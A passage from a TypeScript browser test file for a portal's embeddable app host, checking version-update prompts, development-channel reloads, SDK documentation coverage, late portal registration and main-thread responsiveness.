    ["https://1m8usercontent.com", "https://1m8usercontent.com", "https://content.example", "", "", "", "", "", ""]);
});

test("a published app offers its new version; a development frame follows the files", async () => {
  const published = await open(browser, FILES);
  await inside(published.page).locator("#done").waitFor({ timeout: 20000 });
  const announce = (page: Page, topic: string, payload: unknown) => page.evaluate(([name, body]) => { for (const entry of (window as any).live) if (String(name).startsWith(entry.prefix)) entry.handler({ topic: name, payload: body }); }, [topic, payload] as const);
  published.setVersion(2);
  await announce(published.page, `app-studio.app.${APP}.published`, { app_id: APP, version: 2 });
  await published.page.locator(".fm-app-host-update button").waitFor();
  assert.equal(published.seen.sessions, 1, "nothing reloads by itself");
  await published.page.locator(".fm-app-host-update button").click();
  await inside(published.page).locator("#done").waitFor({ timeout: 20000 });
  assert.equal(published.seen.sessions, 2);
  await announce(published.page, `app-studio.app.${APP}.head`, { app_id: APP, head: "c_2" });
  await published.page.waitForTimeout(400);
  assert.equal(published.seen.sessions, 2, "development changes never touch the published app");
  await published.page.close();

  const development = await open(browser, FILES, { channel: "development" });
  await inside(development.page).locator("#done").waitFor({ timeout: 20000 });
  assert.match(String(await development.page.locator(".fm-app-host-bar").textContent()), /Development version/);
  await announce(development.page, `app-studio.app.${APP}.head`, { app_id: APP, head: "c_2" });
  await assert.doesNotReject(async () => { for (let tries = 0; tries < 60 && development.seen.sessions < 2; tries += 1) await development.page.waitForTimeout(50); });
  assert.equal(development.seen.sessions, 2, "the frame reloads when the files change");
  assert.deepEqual([...new Set(development.seen.reads.map((read) => read.channel))], ["development"]);
  await development.page.close();
});

test("the kit's documents name everything the kit gives an app", async () => {
  // The models that write apps only know what the documents say. Anything the kit exposes and the documents do not
  // mention would never be used; anything the documents name that the kit does not have would be used wrongly.
  const { page } = await open(browser, FILES);
  const frame = inside(page);
  await frame.locator("#done").waitFor({ timeout: 20000 });
  // Passed as text: a function declared here would be compiled with a helper the frame does not have.
  const exposed = await frame.locator("body").evaluate(`(() => {
    const keys = (value) => value && typeof value === "object" ? Object.keys(value) : [];
    return { fm: [...keys(window.fm), "context", "online"], data: keys(window.fm.data), actions: keys(window.fm.actions), storage: keys(window.fm.storage), fmUi: keys(window.fm.ui), media: keys(window.fm.media),
      permissions: keys(window.fm.permissions), format: keys(window.fm.format), ui: keys(window.ui) };
  })()`) as { fm: string[]; data: string[]; actions: string[]; storage: string[]; fmUi: string[]; media: string[]; permissions: string[]; format: string[]; ui: string[] };
  const sdk = await publicFile("app-kit/v1/docs/sdk.md"), uiDoc = await publicFile("app-kit/v1/docs/ui.md");
  const groups: Record<string, string[]> = { data: exposed.data, actions: exposed.actions, storage: exposed.storage, ui: exposed.fmUi, media: exposed.media, permissions: exposed.permissions, format: exposed.format };
  const missing: string[] = [];
  for (const key of exposed.fm) if (!sdk.includes(`fm.${key}`)) missing.push(`fm.${key}`);
  for (const [group, keys] of Object.entries(groups)) for (const key of keys) if (!sdk.includes(`fm.${group}.${key}`)) missing.push(`fm.${group}.${key}`);
  for (const key of exposed.ui) if (!uiDoc.includes(`ui.${key}`)) missing.push(`ui.${key}`);
  assert.deepEqual(missing, [], "every kit function is in sdk.md or ui.md");
  const named = [...new Set([...uiDoc.matchAll(/(?<!fm\.)\bui\.([a-zA-Z]+)\b/g)].map((match) => match[1]!))].filter((name) => !exposed.ui.includes(name));
  assert.deepEqual(named, [], "ui.md names only builders the kit has");
  const fmNamed = [...new Set([...sdk.matchAll(/\bfm\.(data|actions|storage|ui|media|permissions|format)\.([a-zA-Z]+)\b/g)].map((match) => `${match[1]}.${match[2]}`))]
    .filter((name) => { const [group, key] = name.split(".") as [string, string]; return !groups[group]!.includes(key); });
  assert.deepEqual(fmNamed, [], "sdk.md names only calls the kit has");
  await page.close();
});

test("apps are added to the portal even when the portal was not ready when the host loaded", async () => {
  // Found on dev: the host script runs before the portal knows its organization. That first look returned before
  // asking for anything and left its finished run in the slot, so every later look returned it too and a published
  // app never reached the apps menu. The portal says when it is ready; the host must look again then.
  const page = await browser.newPage({ viewport: { width: 900, height: 600 } });
  let asked = 0;
  await page.route("**/*", async (route) => {
    const url = new URL(route.request().url());
    if (url.pathname.startsWith("/libraries/")) return route.fulfill({ contentType: "application/javascript", body: await publicFile(url.pathname.slice(1)) });
    if (url.pathname.endsWith("/runtime/apps")) {
      asked += 1;
      return route.fulfill({ contentType: "application/json", body: JSON.stringify({ ok: true, apps: [{ id: APP, title: "Punch list", icon: "fa-list-check", color: "#123456", version: 1, kit: "1", channel: "published",
        surfaces: [{ kind: "portal_tab", id: `custom.${APP}.tab`, title: "Punch list", icon: "fa-list-check", visible: { desktop: true, mobile: true }, layout: {} }] }] }) });
    }
    if (url.pathname === "/") return route.fulfill({ contentType: "text/html", body: `<!doctype html><html><head><meta charset="utf-8"><title>Portal</title></head><body><script>
      window.registered = [];
      window.PlatformAPI = { baseUrl: () => location.origin + "/v1/platform", request: async (url) => (await fetch(url)).json() };
      window.FirstMateEmbeddableApps = { registerManifest: () => {}, registerApp: (definition) => window.registered.push(definition.id), unregisterApp: () => {}, appVisibleHere: () => true };
    </script><script src="/libraries/app-host/app-host.js"></script></body></html>` });
    return route.fulfill({ status: 404, body: "" });
  });
  await page.goto("http://host.test/");
  await page.waitForFunction(() => !!(window as any).FirstMateAppHost);
  await page.evaluate(() => (window as any).FirstMateAppHost.registerApps());
  assert.equal(asked, 0, "with no organization yet there is nothing to ask for");
  // The portal finishes starting, and says so.
  await page.evaluate(`window.__APP = { orgId: "${ORG}" }; window.dispatchEvent(new CustomEvent("fm:capabilities:updated"));`);
  await page.waitForFunction(() => (window as any).registered.length === 1, undefined, { timeout: 5000 });
  assert.deepEqual(await page.evaluate(() => (window as any).registered), [`custom.${APP}.tab`]);
  assert.equal(asked, 1);
  await page.close();
});

test("an open app leaves the page it is in free to work", async () => {
  // The frame shares the page's main thread. Measured on dev: with an app open the portal was blocked for seconds
  // at a time. A message channel is not slowed down the way timers and frames are, so the longest wait between two
  // messages is how long the page was stuck.
  const { page } = await open(browser, FILES);
  await page.setViewportSize({ width: 1846, height: 1089 });
  const frame = inside(page);
  await frame.locator("#done").waitFor({ timeout: 20000 });
  const stuck = await page.evaluate(`new Promise((resolve) => {
    const channel = new MessageChannel(); let last = performance.now(), longest = 0, blocked = 0; const started = last;
    channel.port1.onmessage = () => { const now = performance.now(); const gap = now - last; last = now; if (gap > longest) longest = gap; if (gap > 50) blocked += gap;
      if (now - started > 8000) resolve({ longest: Math.round(longest), blocked: Math.round(blocked) }); else setTimeout(() => channel.port2.postMessage(0), 0); };
    channel.port2.postMessage(0);
  })`) as { longest: number; blocked: number };
  assert.ok(stuck.longest < 500 && stuck.blocked < 1500, `the page stays free while an app is open: ${JSON.stringify(stuck)}`);
  await page.close();
});
